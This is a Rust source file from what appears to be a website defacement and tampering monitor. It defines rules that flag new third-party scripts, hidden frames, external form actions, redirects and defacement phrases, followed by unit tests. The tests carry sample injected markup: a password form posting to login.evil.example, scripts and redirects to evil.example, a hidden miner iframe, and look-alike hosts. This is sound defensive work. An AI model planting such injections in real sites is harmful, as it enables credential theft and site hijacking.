//! The rules. Each is a unit struct with a stable id; see `docs/signals.md`.

use std::collections::BTreeSet;
use std::sync::LazyLock;

use scraper::{ElementRef, Html, Selector};
use serde_json::json;
use url::Url;

use super::{Config, Document, Hit, Meta, Rule, Severity, fold};
use crate::html::{collapse_whitespace, excerpt};

/// Every rule, in the order signals are reported.
pub static RULES: &[&dyn Rule] = &[
    &TitleChanged,
    &NewScriptSrc,
    &NewInlineScript,
    &NewIframe,
    &FormActionExternal,
    &ContentShrank,
    &DefacementPhrase,
    &DomStructureShift,
    &MetaRefreshExternal,
    &JsRedirectExternal,
    &StatusRegressed,
    &FinalHostChanged,
    &VisualChange,
];

/// Most values listed in a signal's details.
const MAX_LISTED: usize = 10;
/// Longest quoted value in a message.
const MAX_QUOTE: usize = 120;

fn selector(css: &str) -> Selector {
    Selector::parse(css).expect("static selector")
}

static TITLE: LazyLock<Selector> = LazyLock::new(|| selector("title"));
static SCRIPT: LazyLock<Selector> = LazyLock::new(|| selector("script"));
static IFRAME: LazyLock<Selector> = LazyLock::new(|| selector("iframe, frame"));
static FORM: LazyLock<Selector> = LazyLock::new(|| selector("form[action]"));
static BASE: LazyLock<Selector> = LazyLock::new(|| selector("base[href]"));
static META_REFRESH: LazyLock<Selector> = LazyLock::new(|| selector("meta[http-equiv][content]"));

pub struct TitleChanged;

impl Rule for TitleChanged {
    fn id(&self) -> &'static str {
        "title_changed"
    }
    fn description(&self) -> &'static str {
        "The page title changed."
    }
    fn default_severity(&self) -> Severity {
        Severity::Low
    }
    fn check(&self, before: &Document, after: &Document, _: &Meta<'_>, _: &Config) -> Option<Hit> {
        let (old, new) = (title(before.html.as_ref()?), title(after.html.as_ref()?));
        if fold(&old) == fold(&new) {
            return None;
        }
        let message = match (old.is_empty(), new.is_empty()) {
            (_, true) => format!("Title \"{}\" was removed", excerpt(&old, MAX_QUOTE)),
            (true, false) => format!("Title set to \"{}\"", excerpt(&new, MAX_QUOTE)),
            _ => format!(
                "Title changed from \"{}\" to \"{}\"",
                excerpt(&old, MAX_QUOTE),
                excerpt(&new, MAX_QUOTE)
            ),
        };
        Some(Hit {
            message,
            details: json!({ "before": old, "after": new }),
        })
    }
}

fn title(html: &Html) -> String {
    html.select(&TITLE)
        .next()
        .map(|t| collapse_whitespace(&t.text().collect::<String>()))
        .unwrap_or_default()
}

pub struct NewScriptSrc;

impl Rule for NewScriptSrc {
    fn id(&self) -> &'static str {
        "new_script_src"
    }
    fn description(&self) -> &'static str {
        "A script now loads from a third-party host the page did not load scripts from before."
    }
    fn default_severity(&self) -> Severity {
        Severity::High
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        meta: &Meta<'_>,
        _: &Config,
    ) -> Option<Hit> {
        new_third_party(before, after, meta, &SCRIPT, "src", meta.script_allowlist).map(|found| {
            let message = match found.hosts.as_slice() {
                [host] => format!("New script from {host} ({})", found.urls[0]),
                hosts => format!("New scripts from {}", list(hosts)),
            };
            Hit {
                message,
                details: json!({ "hosts": found.hosts, "urls": found.urls }),
            }
        })
    }
}

pub struct NewIframe;

impl Rule for NewIframe {
    fn id(&self) -> &'static str {
        "new_iframe"
    }
    fn description(&self) -> &'static str {
        "A frame now embeds a third-party host the page did not embed before."
    }
    fn default_severity(&self) -> Severity {
        Severity::Medium
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        meta: &Meta<'_>,
        _: &Config,
    ) -> Option<Hit> {
        new_third_party(before, after, meta, &IFRAME, "src", &[]).map(|found| {
            let hidden = if found.hidden { "hidden " } else { "" };
            let message = match found.hosts.as_slice() {
                [host] => format!("New {hidden}frame from {host} ({})", found.urls[0]),
                hosts => format!("New {hidden}frames from {}", list(hosts)),
            };
            Hit {
                message,
                details: json!({ "hosts": found.hosts, "urls": found.urls, "hidden": found.hidden }),
            }
        })
    }
}

pub struct FormActionExternal;

impl Rule for FormActionExternal {
    fn id(&self) -> &'static str {
        "form_action_external"
    }
    fn description(&self) -> &'static str {
        "A form now submits to a third-party host it did not submit to before."
    }
    fn default_severity(&self) -> Severity {
        Severity::High
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        meta: &Meta<'_>,
        _: &Config,
    ) -> Option<Hit> {
        new_third_party(before, after, meta, &FORM, "action", &[]).map(|found| {
            let message = match found.hosts.as_slice() {
                [host] => format!("A form now submits to {host} ({})", found.urls[0]),
                hosts => format!("Forms now submit to {}", list(hosts)),
            };
            Hit {
                message,
                details: json!({ "hosts": found.hosts, "urls": found.urls }),
            }
        })
    }
}

/// Third-party hosts referenced by `attr` on elements matching `selector`
/// in `after` but not in `before`.
struct NewHosts {
    hosts: Vec<String>,
    /// One example URL per host, in the same order.
    urls: Vec<String>,
    /// Any of the new elements is hidden (frames only).
    hidden: bool,
}

fn new_third_party(
    before: &Document,
    after: &Document,
    meta: &Meta<'_>,
    selector: &Selector,
    attr: &str,
    allowed: &[String],
) -> Option<NewHosts> {
    let (before, after) = (before.html.as_ref()?, after.html.as_ref()?);
    let page_host = meta.url.and_then(host);
    let seen: BTreeSet<String> = links(before, meta.url, selector, attr)
        .map(|(url, _)| source_key(&url))
        .collect();
    let mut found = NewHosts {
        hosts: Vec::new(),
        urls: Vec::new(),
        hidden: false,
    };
    for (url, element) in links(after, meta.url, selector, attr) {
        let key = source_key(&url);
        let first_party = host(&url)
            .zip(page_host.as_deref())
            .is_some_and(|(h, page)| same_site(&h, page));
        if first_party || seen.contains(&key) || allowed.iter().any(|a| same_site(&key, a)) {
            continue;
        }
        found.hidden |= is_hidden(&element);
        if !found.hosts.contains(&key) && found.hosts.len() < MAX_LISTED {
            found.hosts.push(key);
            found.urls.push(excerpt(url.as_str(), MAX_QUOTE));
        }
    }
    (!found.hosts.is_empty()).then_some(found)
}

/// Absolute URLs from `attr` on matching elements, resolved against the
/// document's `<base href>` (if any) and the page URL.
fn links<'a>(
    html: &'a Html,
    page: Option<&'a Url>,
    selector: &'a Selector,
    attr: &'a str,
) -> impl Iterator<Item = (Url, ElementRef<'a>)> + 'a {
    let base = html
        .select(&BASE)
        .next()
        .and_then(|b| b.attr("href"))
        .and_then(|href| resolve(page, href.trim()))
        .or_else(|| page.cloned());
    html.select(selector).filter_map(move |el| {
        let raw = el.attr(attr)?.trim();
        if raw.is_empty() {
            return None;
        }
        Some((resolve(base.as_ref(), raw)?, el))
    })
}

fn resolve(base: Option<&Url>, raw: &str) -> Option<Url> {
    match base {
        Some(base) => base.join(raw).ok(),
        None => Url::parse(raw).ok(),
    }
}

/// Lowercase ASCII host with any trailing dot removed. `url` applies IDNA,
/// so a look-alike Unicode host shows up in its `xn--` form and never
/// equals the real one.
fn host(url: &Url) -> Option<String> {
    let host = url.host_str()?.trim_end_matches('.').to_ascii_lowercase();
    (!host.is_empty()).then_some(host)
}

/// The host for http(s) sources, else the scheme (`data:`, `javascript:`).
fn source_key(url: &Url) -> String {
    match host(url) {
        Some(h) if matches!(url.scheme(), "http" | "https") => h,
        _ => format!("{}:", url.scheme()),
    }
}

/// `host` is the page's own host or a subdomain of it (ignoring a leading
/// `www.` on the page host), so `static.example.com` is first-party for
/// `www.example.com` but `example.com.evil.net` is not.
fn same_site(host: &str, page_host: &str) -> bool {
    let site = page_host.strip_prefix("www.").unwrap_or(page_host);
    host == page_host
        || host == site
        || host
            .strip_suffix(site)
            .is_some_and(|prefix| prefix.ends_with('.'))
}

fn is_hidden(el: &ElementRef<'_>) -> bool {
    let tiny = |a: &str| {
        el.attr(a)
            .map(|v| v.trim().trim_end_matches("px"))
            .is_some_and(|v| v == "0" || v == "1")
    };
    let style = el
        .attr("style")
        .unwrap_or_default()
        .to_ascii_lowercase()
        .replace(' ', "");
    tiny("width")
        || tiny("height")
        || el.attr("hidden").is_some()
        || style.contains("display:none")
        || style.contains("visibility:hidden")
}

pub struct NewInlineScript;

impl Rule for NewInlineScript {
    fn id(&self) -> &'static str {
        "new_inline_script"
    }
    fn description(&self) -> &'static str {
        "The page has more inline scripts than before, with code not seen before."
    }
    fn default_severity(&self) -> Severity {
        Severity::Medium
    }
    fn check(&self, before: &Document, after: &Document, _: &Meta<'_>, _: &Config) -> Option<Hit> {
        let old = inline_scripts(before.html.as_ref()?);
        let new = inline_scripts(after.html.as_ref()?);
        // Pages rewrite inline scripts all the time (nonces, timestamps,
        // state blobs), so only an increase in their number counts.
        if new.len() <= old.len() {
            return None;
        }
        let seen: BTreeSet<String> = old.iter().map(|s| fingerprint(s)).collect();
        let added: Vec<String> = new
            .iter()
            .filter(|s| !seen.contains(&fingerprint(s)))
            .map(|s| excerpt(&collapse_whitespace(s), MAX_QUOTE))
            .take(MAX_LISTED)
            .collect();
        let first = added.first()?;
        let message = match added.len() {
            1 => format!("New inline script: {first}"),
            n => format!("{n} new inline scripts, the first: {first}"),
        };
        Some(Hit {
            message,
            details: json!({ "before_count": old.len(), "after_count": new.len(), "excerpts": added }),
        })
    }
}

/// Bodies of inline JavaScript blocks. Data blocks (JSON, templates) are
/// not code and are skipped.
fn inline_scripts(html: &Html) -> Vec<String> {
    html.select(&SCRIPT)
        .filter(|s| s.attr("src").is_none())
        .filter(|s| {
            s.attr("type").is_none_or(|t| {
                let t = t.trim().to_ascii_lowercase();
                t.is_empty()
                    || t == "module"
                    || t.contains("javascript")
                    || t.contains("ecmascript")
            })
        })
        .map(|s| s.text().collect::<String>())
        .filter(|s| !s.trim().is_empty())
        .collect()
}

/// Script text with whitespace collapsed and every digit replaced, so
/// counters and timestamps do not make old code look new.
fn fingerprint(code: &str) -> String {
    collapse_whitespace(code)
        .chars()
        .map(|c| if c.is_ascii_digit() { '0' } else { c })
        .collect()
}

pub struct ContentShrank;

impl Rule for ContentShrank {
    fn id(&self) -> &'static str {
        "content_shrank"
    }
    fn description(&self) -> &'static str {
        "The page's text shrank to a small fraction of its previous size."
    }
    fn default_severity(&self) -> Severity {
        Severity::Medium
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        _: &Meta<'_>,
        config: &Config,
    ) -> Option<Hit> {
        let (old, new) = (before.size(), after.size());
        if old < config.min_body_for_shrink || new as f64 >= old as f64 * config.shrink_ratio {
            return None;
        }
        let percent = new * 100 / old;
        Some(Hit {
            message: format!("Page text shrank from {old} to {new} bytes ({percent}% of before)"),
            details: json!({ "before_bytes": old, "after_bytes": new, "ratio": new as f64 / old as f64 }),
        })
    }
}

pub struct DefacementPhrase;

impl Rule for DefacementPhrase {
    fn id(&self) -> &'static str {
        "defacement_phrase"
    }
    fn description(&self) -> &'static str {
        "Text often left by defacers (\"hacked by\" and similar) newly appeared."
    }
    fn default_severity(&self) -> Severity {
        Severity::High
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        _: &Meta<'_>,
        config: &Config,
    ) -> Option<Hit> {
        let (old, new) = (fold(&before.text), fold(&after.text));
        let mut phrases = Vec::new();
        let mut context = None;
        for phrase in &config.phrases {
            if let Some(at) = find_word(&new, phrase)
                && find_word(&old, phrase).is_none()
            {
                context.get_or_insert_with(|| surrounding(&new, at, phrase.len()));
                phrases.push(phrase.clone());
            }
        }
        let context = context?;
        let message = match phrases.as_slice() {
            [one] => format!("Defacement phrase \"{one}\" appeared: \"{context}\""),
            many => format!(
                "Defacement phrases {} appeared: \"{context}\"",
                quoted(many)
            ),
        };
        Some(Hit {
            message,
            details: json!({ "phrases": phrases, "context": context }),
        })
    }
}

/// Byte offset of `phrase` in `text` as whole words.
fn find_word(text: &str, phrase: &str) -> Option<usize> {
    let is_word = |c: Option<char>| c.is_some_and(char::is_alphanumeric);
    text.match_indices(phrase).map(|(at, _)| at).find(|&at| {
        let first = phrase.chars().next();
        let last = phrase.chars().next_back();
        let before = text[..at].chars().next_back();
        let after = text[at + phrase.len()..].chars().next();
        // Only require a boundary where the phrase itself starts or ends
        // with a word character ("greetz:" may be followed by anything).
        !(is_word(first) && is_word(before)) && !(is_word(last) && is_word(after))
    })
}

/// The phrase with up to 40 characters either side.
fn surrounding(text: &str, at: usize, len: usize) -> String {
    let start = text[..at]
        .char_indices()
        .rev()
        .nth(39)
        .map_or(0, |(i, _)| i);
    let end = text[at + len..]
        .char_indices()
        .nth(40)
        .map_or(text.len(), |(i, _)| at + len + i);
    let mut out = text[start..end].replace('\n', " ");
    if start > 0 {
        out.insert(0, '…');
    }
    if end < text.len() {
        out.push('…');
    }
    out
}

/// Element names in document order, capped so huge pages stay cheap.
const MAX_TAGS: usize = 5000;
/// Pages with fewer elements than this (on both sides) are too small for a
/// structure distance to mean much.
const MIN_TAGS: usize = 20;

pub struct DomStructureShift;

impl Rule for DomStructureShift {
    fn id(&self) -> &'static str {
        "dom_structure_shift"
    }
    fn description(&self) -> &'static str {
        "The page's element structure changed far more than routine edits do."
    }
    fn default_severity(&self) -> Severity {
        Severity::Medium
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        _: &Meta<'_>,
        config: &Config,
    ) -> Option<Hit> {
        let (old, new) = (tags(before.html.as_ref()?), tags(after.html.as_ref()?));
        if old.len().max(new.len()) < MIN_TAGS {
            return None;
        }
        let distance = tag_distance(&old, &new);
        if distance < config.dom_distance_threshold {
            return None;
        }
        Some(Hit {
            message: format!(
                "Page structure changed by {:.0}% ({} elements before, {} after)",
                distance * 100.0,
                old.len(),
                new.len()
            ),
            details: json!({
                "distance": distance,
                "threshold": config.dom_distance_threshold,
                "before_elements": old.len(),
                "after_elements": new.len(),
            }),
        })
    }
}

fn tags(html: &Html) -> Vec<&str> {
    html.root_element()
        .descendent_elements()
        .map(|e| e.value().name())
        .take(MAX_TAGS)
        .collect()
}

/// 0 when the tag sequences are identical, 1 when they share nothing:
/// one minus the share of tags a minimal diff keeps. The diff gives up after
/// a short deadline on pathological input and reports what it has.
pub fn tag_distance(old: &[&str], new: &[&str]) -> f64 {
    if old.is_empty() && new.is_empty() {
        return 0.0;
    }
    let deadline = std::time::Instant::now() + std::time::Duration::from_millis(250);
    let ops =
        similar::capture_diff_slices_deadline(similar::Algorithm::Myers, old, new, Some(deadline));
    1.0 - f64::from(similar::diff_ratio(&ops, old.len(), new.len()))
}

pub struct MetaRefreshExternal;

impl Rule for MetaRefreshExternal {
    fn id(&self) -> &'static str {
        "meta_refresh_external"
    }
    fn description(&self) -> &'static str {
        "A <meta http-equiv=\"refresh\"> now sends visitors to a third-party host."
    }
    fn default_severity(&self) -> Severity {
        Severity::High
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        meta: &Meta<'_>,
        _: &Config,
    ) -> Option<Hit> {
        let targets = |doc: &Document| -> Option<Vec<String>> {
            let html = doc.html.as_ref()?;
            Some(
                html.select(&META_REFRESH)
                    .filter(|m| {
                        m.attr("http-equiv")
                            .is_some_and(|v| v.trim().eq_ignore_ascii_case("refresh"))
                    })
                    .filter_map(|m| refresh_target(m.attr("content")?))
                    .collect(),
            )
        };
        new_redirects(targets(before)?, targets(after)?, meta).map(|found| Hit {
            message: format!(
                "Meta refresh now redirects to {} ({})",
                found.hosts[0], found.urls[0]
            ),
            details: json!({ "hosts": found.hosts, "urls": found.urls }),
        })
    }
}

/// The URL in a refresh `content` such as `0; url='https://x.example/'`.
fn refresh_target(content: &str) -> Option<String> {
    let (_, rest) = content
        .split_once(';')
        .or_else(|| content.split_once(','))?;
    let rest = rest.trim_start();
    let url = if rest
        .get(..4)
        .is_some_and(|prefix| prefix.eq_ignore_ascii_case("url="))
    {
        &rest[4..]
    } else {
        rest
    };
    let url = url.trim().trim_matches(|c| c == '\'' || c == '"').trim();
    (!url.is_empty()).then(|| url.to_owned())
}

pub struct JsRedirectExternal;

impl Rule for JsRedirectExternal {
    fn id(&self) -> &'static str {
        "js_redirect_external"
    }
    fn description(&self) -> &'static str {
        "An inline script now sets location to a third-party host."
    }
    fn default_severity(&self) -> Severity {
        Severity::High
    }
    fn check(
        &self,
        before: &Document,
        after: &Document,
        meta: &Meta<'_>,
        _: &Config,
    ) -> Option<Hit> {
        let targets = |doc: &Document| -> Option<Vec<String>> {
            let scripts = inline_scripts(doc.html.as_ref()?);
            Some(scripts.iter().flat_map(|s| js_redirects(s)).collect())
        };
        new_redirects(targets(before)?, targets(after)?, meta).map(|found| Hit {
            message: format!(
                "A script now redirects to {} ({})",
                found.hosts[0], found.urls[0]
            ),
            details: json!({ "hosts": found.hosts, "urls": found.urls }),
        })
    }
}

/// String literals assigned to `location`, `location.href` or passed to
/// `location.replace()` / `location.assign()`. A simple scan, not a parser:
/// it catches the usual injected one-liners, not obfuscated code.
pub fn js_redirects(code: &str) -> Vec<String> {
    let mut found = Vec::new();
    for (at, _) in code.match_indices("location") {
        let rest = &code[at + "location".len()..];
        let rest = rest.strip_prefix(".href").unwrap_or(rest).trim_start();
        let rest = if let Some(r) = rest.strip_prefix('=') {
            if r.starts_with('=') {
                continue;
            }
            r
        } else if let Some(r) = rest
            .strip_prefix(".replace(")
            .or_else(|| rest.strip_prefix(".assign("))
        {
            r
        } else {
            continue;
        };
        let rest = rest.trim_start();
        let Some(quote) = rest
            .chars()
            .next()
            .filter(|c| matches!(c, '\'' | '"' | '`'))
        else {
            continue;
        };
        let inner = &rest[1..];
        if let Some(end) = inner.find(quote) {
            found.push(inner[..end].to_owned());
        }
    }
    found
}

/// Redirect targets in `after` on third-party hosts that `before` did not
/// already redirect to.
fn new_redirects(before: Vec<String>, after: Vec<String>, meta: &Meta<'_>) -> Option<NewHosts> {
    let page_host = meta.url.and_then(host);
    let resolve_host = |raw: &str| {
        let url = resolve(meta.url, raw)?;
        matches!(url.scheme(), "http" | "https").then_some(())?;
        Some((host(&url)?, url))
    };
    let seen: BTreeSet<String> = before
        .iter()
        .filter_map(|r| resolve_host(r))
        .map(|(h, _)| h)
        .collect();
    let mut found = NewHosts {
        hosts: Vec::new(),
        urls: Vec::new(),
        hidden: false,
    };
    for (h, url) in after.iter().filter_map(|r| resolve_host(r)) {
        let first_party = page_host.as_deref().is_some_and(|p| same_site(&h, p));
        if first_party || seen.contains(&h) || found.hosts.contains(&h) {
            continue;
        }
        if found.hosts.len() < MAX_LISTED {
            found.hosts.push(h);
            found.urls.push(excerpt(url.as_str(), MAX_QUOTE));
        }
    }
    (!found.hosts.is_empty()).then_some(found)
}

pub struct StatusRegressed;

impl Rule for StatusRegressed {
    fn id(&self) -> &'static str {
        "status_regressed"
    }
    fn description(&self) -> &'static str {
        "The page answered with a non-2xx status after a 2xx one."
    }
    fn default_severity(&self) -> Severity {
        Severity::Medium
    }
    fn check(&self, _: &Document, _: &Document, meta: &Meta<'_>, _: &Config) -> Option<Hit> {
        let (old, new) = (meta.before_status?, meta.status?);
        if !(200..300).contains(&old) || (200..300).contains(&new) {
            return None;
        }
        Some(Hit {
            message: format!("Status went from {old} to {new}"),
            details: json!({ "before": old, "after": new }),
        })
    }
}

pub struct FinalHostChanged;

impl Rule for FinalHostChanged {
    fn id(&self) -> &'static str {
        "final_host_changed"
    }
    fn description(&self) -> &'static str {
        "After redirects, the page now ends up on a different site than before."
    }
    fn default_severity(&self) -> Severity {
        Severity::Medium
    }
    fn check(&self, _: &Document, _: &Document, meta: &Meta<'_>, _: &Config) -> Option<Hit> {
        let (old, new) = (host(meta.before_url?)?, host(meta.url?)?);
        // Moving within a site, or onto the host the watch now points at
        // (its URL was edited), is not a hijack.
        let related = |h: &str| same_site(&new, h) || same_site(h, &new);
        if related(&old) || meta.watch_url.and_then(host).is_some_and(|w| related(&w)) {
            return None;
        }
        Some(Hit {
            message: format!("The page now ends up on {new} instead of {old}"),
            details: json!({
                "before": old,
                "after": new,
                "final_url": excerpt(meta.url?.as_str(), MAX_QUOTE),
            }),
        })
    }
}

pub struct VisualChange;

impl Rule for VisualChange {
    fn id(&self) -> &'static str {
        "visual_change"
    }
    fn description(&self) -> &'static str {
        "The rendered page screenshot changed by more than the watch's visual threshold."
    }
    fn default_severity(&self) -> Severity {
        Severity::Medium
    }
    fn check(&self, _: &Document, _: &Document, meta: &Meta<'_>, _: &Config) -> Option<Hit> {
        let pct = meta.visual_change_pct?;
        if pct <= 0.0 || pct < meta.visual_threshold_pct {
            return None;
        }
        let rounded_pct = (f64::from(pct) * 100.0).round() / 100.0;
        let rounded_threshold = (f64::from(meta.visual_threshold_pct) * 100.0).round() / 100.0;
        Some(Hit {
            message: format!(
                "Screenshot changed by {rounded_pct:.2}% (threshold {rounded_threshold:.2}%)"
            ),
            details: json!({
                "change_pct": rounded_pct,
                "threshold_pct": rounded_threshold,
            }),
        })
    }
}

fn list(items: &[String]) -> String {
    items.join(", ")
}

fn quoted(items: &[String]) -> String {
    items
        .iter()
        .map(|i| format!("\"{i}\""))
        .collect::<Vec<_>>()
        .join(", ")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::html::HtmlLimits;
    use crate::signals::Overrides;

    const PAGE: &str = "https://www.example.com/news/";

    fn doc(body: &str) -> Document {
        Document::new(body, Some("text/html"), &HtmlLimits::default())
    }

    fn run(rule: &dyn Rule, before: &str, after: &str) -> Option<Hit> {
        run_with(rule, before, after, &Config::default())
    }

    fn run_with(rule: &dyn Rule, before: &str, after: &str, config: &Config) -> Option<Hit> {
        let url = Url::parse(PAGE).unwrap();
        let overrides = Overrides::new();
        let meta = Meta {
            url: Some(&url),
            overrides: &overrides,
            ..Meta::default()
        };
        rule.check(&doc(before), &doc(after), &meta, config)
    }

    #[test]
    fn title_changed() {
        let hit = run(
            &TitleChanged,
            "<title>Home</title>",
            "<title>Hacked by X</title>",
        )
        .unwrap();
        assert_eq!(
            hit.message,
            "Title changed from \"Home\" to \"Hacked by X\""
        );
        assert_eq!(hit.details["after"], "Hacked by X");
        assert!(
            run(
                &TitleChanged,
                "<title>Home</title>",
                "<title> Home\n</title>"
            )
            .is_none()
        );
        assert!(run(&TitleChanged, "<title>Home</title>", "<title>HOME</title>").is_none());
        assert!(run(&TitleChanged, "<p>a", "<p>b").is_none());
        assert_eq!(
            run(&TitleChanged, "<title>Home</title>", "<p>gone")
                .unwrap()
                .message,
            "Title \"Home\" was removed"
        );
    }

    #[test]
    fn new_script_src() {
        let hit = run(
            &NewScriptSrc,
            "<script src='/app.js'></script><script src='https://cdn.example.net/lib.js'></script>",
            "<script src='/app.2.js'></script><script src='https://cdn.example.net/lib2.js'></script>\
             <script src='//evil.example/x.js'></script>",
        )
        .unwrap();
        assert_eq!(
            hit.message,
            "New script from evil.example (https://evil.example/x.js)"
        );
        assert_eq!(hit.details["hosts"], json!(["evil.example"]));
        // First-party hosts, including subdomains, never count.
        assert!(
            run(
                &NewScriptSrc,
                "",
                "<script src='https://static.example.com/a.js'></script>\
                 <script src='https://example.com/b.js'></script>"
            )
            .is_none()
        );
        // A host that merely ends with the site name is third-party.
        assert!(
            run(
                &NewScriptSrc,
                "",
                "<script src='https://notexample.com/a.js'></script>"
            )
            .is_some()
        );
        assert!(
            run(
                &NewScriptSrc,
                "",
                "<script src='https://example.com.evil.net/a.js'></script>"
            )
            .is_some()
        );
        assert!(run(&NewScriptSrc, "<p>a", "<p>b").is_none());
    }

    #[test]
    fn hosts_are_compared_after_idna() {
        // Cyrillic "е" in exаmple: shows up as punycode, never as example.com.
        let hit = run(
            &NewScriptSrc,
            "",
            "<script src='https://ex\u{430}mple.com/a.js'></script>",
        )
        .unwrap();
        assert!(hit.message.contains("xn--"), "{}", hit.message);
        // Unicode and punycode spellings of the same host are the same host.
        assert!(
            run(
                &NewScriptSrc,
                "<script src='https://b\u{fc}cher.example/a.js'></script>",
                "<script src='https://xn--bcher-kva.example/b.js'></script>"
            )
            .is_none()
        );
        // Case and trailing dots do not matter.
        assert!(
            run(
                &NewScriptSrc,
                "<script src='https://CDN.example.net/a.js'></script>",
                "<script src='https://cdn.example.net./b.js'></script>"
            )
            .is_none()
        );
    }

    #[test]
    fn base_href_is_respected() {
        let hit = run(
            &NewScriptSrc,
            "<script src='/a.js'></script>",
            "<base href='https://evil.example/'><script src='/a.js'></script>",
        )
        .unwrap();
        assert_eq!(hit.details["hosts"], json!(["evil.example"]));
    }

    #[test]
    fn data_urls_are_sources_too() {
        let hit = run(
            &NewScriptSrc,
            "",
            "<script src='data:text/javascript,alert(1)'></script>",
        )
        .unwrap();
        assert_eq!(hit.details["hosts"], json!(["data:"]));
    }

    #[test]
    fn new_inline_script() {
        let hit = run(
            &NewInlineScript,
            "<script>var t = 1700000000;</script>",
            "<script>var t = 1700000999;</script><script>document.location='https://evil.example'</script>",
        )
        .unwrap();
        assert_eq!(
            hit.message,
            "New inline script: document.location='https://evil.example'"
        );
        // Same count, rewritten content (nonce, state): no signal.
        assert!(
            run(
                &NewInlineScript,
                "<script>window.state={\"a\":1}</script>",
                "<script>window.state={\"a\":2,\"b\":3}</script>"
            )
            .is_none()
        );
        // JSON data blocks and external scripts are not inline code.
        assert!(
            run(
                &NewInlineScript,
                "",
                "<script type='application/ld+json'>{}</script><script src='/a.js'></script>"
            )
            .is_none()
        );
        // An extra copy of a script already present is not new code.
        assert!(
            run(
                &NewInlineScript,
                "<script>track(1)</script>",
                "<script>track(1)</script><script>track(2)</script>"
            )
            .is_none()
        );
    }

    #[test]
    fn new_iframe() {
        let hit = run(
            &NewIframe,
            "<iframe src='https://www.youtube.example/embed/1'></iframe>",
            "<iframe src='https://www.youtube.example/embed/2'></iframe>\
             <iframe src='https://miner.example/' width=0 height=0></iframe>",
        )
        .unwrap();
        assert_eq!(
            hit.message,
            "New hidden frame from miner.example (https://miner.example/)"
        );
        assert_eq!(hit.details["hidden"], true);
        let visible = run(
            &NewIframe,
            "",
            "<iframe src='https://maps.example/x'></iframe>",
        )
        .unwrap();
        assert_eq!(
            visible.message,
            "New frame from maps.example (https://maps.example/x)"
        );
        assert!(
            run(
                &NewIframe,
                "",
                "<iframe src='/embed'></iframe><iframe></iframe>"
            )
            .is_none()
        );
    }

    #[test]
    fn form_action_external() {
        let hit = run(
            &FormActionExternal,
            "<form action='/login'><input type=password></form>",
            "<form action='https://login.evil.example/collect'><input type=password></form>",
        )
        .unwrap();
        assert_eq!(
            hit.message,
            "A form now submits to login.evil.example (https://login.evil.example/collect)"
        );
        assert!(
            run(
                &FormActionExternal,
                "<form action='https://payments.example.org/pay'></form>",
                "<form action='https://payments.example.org/pay?v=2'></form><form action='/search'></form>"
            )
            .is_none()
        );
    }

    #[test]
    fn content_shrank() {
        let long = format!("<p>{}</p>", "word ".repeat(400));
        let hit = run(&ContentShrank, &long, "<p>gone</p>").unwrap();
        assert!(
            hit.message
                .starts_with("Page text shrank from 1999 to 4 bytes"),
            "{}",
            hit.message
        );
        // Shrinking a little is normal.
        let shorter = format!("<p>{}</p>", "word ".repeat(300));
        assert!(run(&ContentShrank, &long, &shorter).is_none());
        // Small pages are too noisy to judge.
        assert!(run(&ContentShrank, "<p>a few words here</p>", "<p>a</p>").is_none());
        // Thresholds are configurable.
        let strict = Config {
            shrink_ratio: 0.9,
            min_body_for_shrink: 10,
            ..Config::default()
        };
        assert!(run_with(&ContentShrank, &long, &shorter, &strict).is_some());
    }

    #[test]
    fn defacement_phrase() {
        let hit = run(
            &DefacementPhrase,
            "<title>Shire Council</title><p>Bin days</p>",
            "<title>Shire Council</title><h1>HACKED BY Th3 Crew</h1>",
        )
        .unwrap();
        assert_eq!(
            hit.message,
            "Defacement phrase \"hacked by\" appeared: \"shire council hacked by th3 crew\""
        );
        // Already present before: not new, no signal.
        assert!(
            run(
                &DefacementPhrase,
                "<p>Our site was hacked by someone in 2019.</p>",
                "<p>Our site was hacked by someone in 2019. Updated.</p>"
            )
            .is_none()
        );
        // Whole words only.
        assert!(run(&DefacementPhrase, "", "<p>shacked bystander</p>").is_none());
        // Markup, entities and zero-width characters do not hide it.
        assert!(
            run(
                &DefacementPhrase,
                "",
                "<p>ha<b>ck</b>ed&#32;b\u{200b}y x</p>"
            )
            .is_some()
        );
        // Script text is not visible text.
        assert!(run(&DefacementPhrase, "", "<script>// hacked by</script>").is_none());
        // Extra phrases from LOOKOUT_PHRASES_FILE.
        assert!(run(&DefacementPhrase, "", "<p>Nous avons piraté ce site</p>").is_none());
        let config = Config::default().with_extra_phrases("nous avons piraté\n");
        assert!(
            run_with(
                &DefacementPhrase,
                "",
                "<p>Nous avons piraté ce site</p>",
                &config
            )
            .is_some()
        );
    }

    #[test]
    fn phrases_also_match_non_html() {
        let before = Document::new("{}", Some("application/json"), &HtmlLimits::default());
        let after = Document::new(
            "{\"msg\":\"pwned by x\"}",
            Some("application/json"),
            &HtmlLimits::default(),
        );
        let url = Url::parse(PAGE).unwrap();
        let meta = Meta {
            url: Some(&url),
            ..Meta::default()
        };
        assert!(
            DefacementPhrase
                .check(&before, &after, &meta, &Config::default())
                .is_some()
        );
        // HTML-only rules skip non-HTML bodies instead of failing.
        assert!(
            NewScriptSrc
                .check(&before, &after, &meta, &Config::default())
                .is_none()
        );
    }

    #[test]
    fn same_site_rules() {
        assert!(same_site("example.com", "www.example.com"));
        assert!(same_site("a.b.example.com", "example.com"));
        assert!(same_site("www.example.com", "www.example.com"));
        assert!(!same_site("example.com.evil.net", "example.com"));
        assert!(!same_site("badexample.com", "example.com"));
    }

    #[test]
    fn script_allowlist_covers_subdomains() {
        let url = Url::parse(PAGE).unwrap();
        let allow = vec!["cdn.example.net".to_owned()];
        let meta = Meta {
            url: Some(&url),
            script_allowlist: &allow,
            ..Meta::default()
        };
        let check = |src: &str| {
            NewScriptSrc.check(
                &doc(""),
                &doc(&format!("<script src='{src}'></script>")),
                &meta,
                &Config::default(),
            )
        };
        assert!(check("https://cdn.example.net/a.js").is_none());
        assert!(check("https://eu.cdn.example.net/a.js").is_none());
        assert!(check("https://cdn.example.net.evil.example/a.js").is_some());
        assert!(check("https://evil.example/a.js").is_some());
    }

    #[test]
    fn dom_structure_shift() {
        let page =
